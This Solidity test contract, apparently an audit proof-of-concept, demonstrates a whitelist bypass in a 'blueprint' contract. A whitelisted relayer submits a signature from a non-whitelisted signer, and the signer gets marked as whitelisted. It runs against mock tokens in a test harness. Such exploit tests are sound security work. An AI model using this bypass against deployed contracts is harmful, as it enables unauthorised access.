// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L06_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private relayer = address(0xB0B);
    uint256 private constant SIGNER_PK = 0xA11CE;
    address private signer;
    bytes32 private proj = keccak256("whitelist-sig-bypass");
    string private base64Proposal = "proposal";
    string private serverURL = "https://example.com";
    uint256 private tokenId = 1;

    function exploit() internal override {
        _impact("token_decimals", 18);

        signer = vm.addr(SIGNER_PK);
        nft = new MockERC721();

        // Normal admin setup: NFT contract and a whitelisted relayer.
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(relayer);
        nft.mint(signer, tokenId);

        assertFalse(blueprint.isWhitelistUser(signer), "signer should not be whitelisted");
        assertTrue(blueprint.isWhitelistUser(relayer), "relayer should be whitelisted");

        bytes32 digest = blueprint.getRequestDeploymentDigest(proj, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(SIGNER_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Whitelisted relayer submits a signature from a non-whitelisted signer.
        vm.prank(relayer);
        bytes32 requestID = blueprint.createAgentWithWhitelistUsersWithSig(
            proj, base64Proposal, address(0), serverURL, tokenId, sig
        );

        // If we reach here, the non-whitelisted signer bypassed the whitelist.
        assertTrue(requestID != bytes32(0), "bypass failed");
        assertTrue(blueprint.isWhitelistUser(signer), "signer was not marked as whitelisted/pickup");
    }
}
